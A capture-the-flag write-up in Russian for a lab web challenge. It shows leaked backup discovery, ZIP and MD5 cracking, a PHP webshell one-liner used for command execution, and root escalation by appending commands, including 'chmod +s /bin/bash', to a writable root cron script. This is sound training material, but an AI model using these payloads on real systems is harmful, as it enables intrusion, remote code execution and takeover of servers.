# AUESCity CityHall — Port 8001

**Platform:** NatCTF | **Category:** Web | **Difficulty:** Easy | **Date:** 2026-05-12 | **Status:** ✅

---

## Target
- **Host:** 192.168.101.25:8001
- **Стек:** Apache 2.4 / PHP / ZIP archive

---

## Суть

> Городской портал с забытым старым admin-панелью. В `robots.txt` слит путь к backup-директории с ZIP-архивом. Внутри — `config.php` с MD5-хешем пароля. После взлома хеша попадаем в панель с загрузкой файлов, заливаем webshell, читаем user flag. Для root используем cron-скрипт, запускаемый от root каждые 5 минут.

---

## Разведка

### Что нашли
- Apache, DocumentRoot = `/var/www/html`
- `/robots.txt` с Disallow на `/cityhall/old-admin/backup/`
- Старая admin-панель по пути `/cityhall/old-admin/`
- Комментарий в HTML: `<!-- TODO: убрать старую панель после миграции /old-admin/ -->`

### Интересные эндпоинты
| Endpoint | Method | Описание |
|----------|--------|----------|
| `/robots.txt` | GET | Слитые Disallow-пути |
| `/cityhall/old-admin/backup/` | GET | Backup-файлы (Directory Listing) |
| `/cityhall/old-admin/` | GET | Старая login-панель |
| `/cityhall/old-admin/panel/` | GET | Admin-панель с upload |
| `/cityhall/uploads/<file>` | GET | Выполнение загруженных файлов |

---

## Эксплуатация

### Шаги

**1. Читаем robots.txt**

```bash
curl http://192.168.101.25:8001/robots.txt
# Находим: Disallow: /cityhall/old-admin/backup/
```

**2. Скачиваем archive.zip**

```bash
curl http://192.168.101.25:8001/cityhall/old-admin/backup/archive.zip -o archive.zip
```

**3. Брутим пароль ZIP**

```bash
zip2john archive.zip > hash.txt
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
# Пароль: 14032009
unzip -P 14032009 archive.zip
```

**4. Ломаем MD5 из config.php**

```bash
cat config.php
# $admin_hash = '482c811da5d5b4bc6d497ffa98491e38';
hashcat -m 0 482c811da5d5b4bc6d497ffa98491e38 /usr/share/wordlists/rockyou.txt
# Результат: [redacted]
```

**5. Логинимся и загружаем webshell**

```bash
# Логин в old-admin: admin / [redacted]
# Через форму загрузки в panel/ — заливаем shell.php
echo '<?php system($_GET["cmd"]); ?>' > shell.php
# Upload через браузер или curl
```

**6. RCE → user flag**

```bash
curl 'http://192.168.101.25:8001/cityhall/uploads/shell.php?cmd=cat+/home/cityuser/user.txt'
```

**7. Privesc через cron (root)**

```bash
# /opt/cityhall_cleanup.sh запускается от root каждые 5 мин
# www-data может писать в него

# ⚠️ Apache запущен с PrivateTmp=yes — /tmp/ изолирован.
# Пишем флаг в uploads директорию, доступную через HTTP.

# Дописываем команду — --data-urlencode кодирует спецсимволы
curl --get --data-urlencode \
  'cmd=echo "cp /root/cityhall_root.txt /var/www/html/cityhall/uploads/r.txt && chmod 777 /var/www/html/cityhall/uploads/r.txt" | tee -a /opt/cityhall_cleanup.sh' \
  'http://192.168.101.25:8001/cityhall/uploads/shell.php'

# Проверяем, что строка добавилась
curl --get --data-urlencode 'cmd=tail -3 /opt/cityhall_cleanup.sh' \
  'http://192.168.101.25:8001/cityhall/uploads/shell.php'

# Ждём до 5 минут, затем читаем флаг через HTTP
curl http://192.168.101.25:8001/cityhall/uploads/r.txt
```

### Итоговый пейлоад
```bash
# Step 1: Достаём ZIP
curl http://192.168.101.25:8001/cityhall/old-admin/backup/archive.zip -o archive.zip
zip2john archive.zip | john --wordlist=/usr/share/wordlists/rockyou.txt

# Step 2: Webshell
curl 'http://192.168.101.25:8001/cityhall/uploads/shell.php?cmd=id'

# Step 3: Root via cron (пишем в uploads, не /tmp — Apache имеет PrivateTmp)
curl --get --data-urlencode \
  'cmd=echo "cp /root/cityhall_root.txt /var/www/html/cityhall/uploads/r.txt && chmod 777 /var/www/html/cityhall/uploads/r.txt" | tee -a /opt/cityhall_cleanup.sh' \
  'http://192.168.101.25:8001/cityhall/uploads/shell.php'
# Ждём 5 мин → curl http://192.168.101.25:8001/cityhall/uploads/r.txt
```

---

## Лут

| Что | Значение |
|-----|----------|
| ZIP пароль | `14032009` |
| Admin creds | `admin:[redacted]` |
| 🚩 Flag 1 (user) | `natctf{REDACTED}` |
| 🚩 Flag 2 (root) | `natctf{REDACTED}` |

---

## Вывод

> MD5 без соли — это CrackStation/hashcat за секунды. Главное найти ZIP — он слитый через robots.txt. Cron-скрипт уязвим только если www-data может в него писать: всегда проверяй `ls -la /opt/*.sh`. Apache имеет `PrivateTmp=yes` — пиши флаг в `/var/www/html/...`, а не в `/tmp/`.

---

## Пейлоады на будущее

```bash
# ZIP crack
zip2john archive.zip > h.txt && john h.txt --wordlist=/usr/share/wordlists/rockyou.txt

# MD5 crack
hashcat -m 0 <hash> /usr/share/wordlists/rockyou.txt

# Cron privesc — дописываем команду в writable скрипт, запускаемый root
echo "chmod +s /bin/bash" >> /opt/writable_cron.sh
```

---

## References
- `/home/cityuser/user.txt` — Flag 1
- `/root/cityhall_root.txt` — Flag 2
- `/opt/cityhall_cleanup.sh` — cron скрипт, запускается root каждые 5 мин
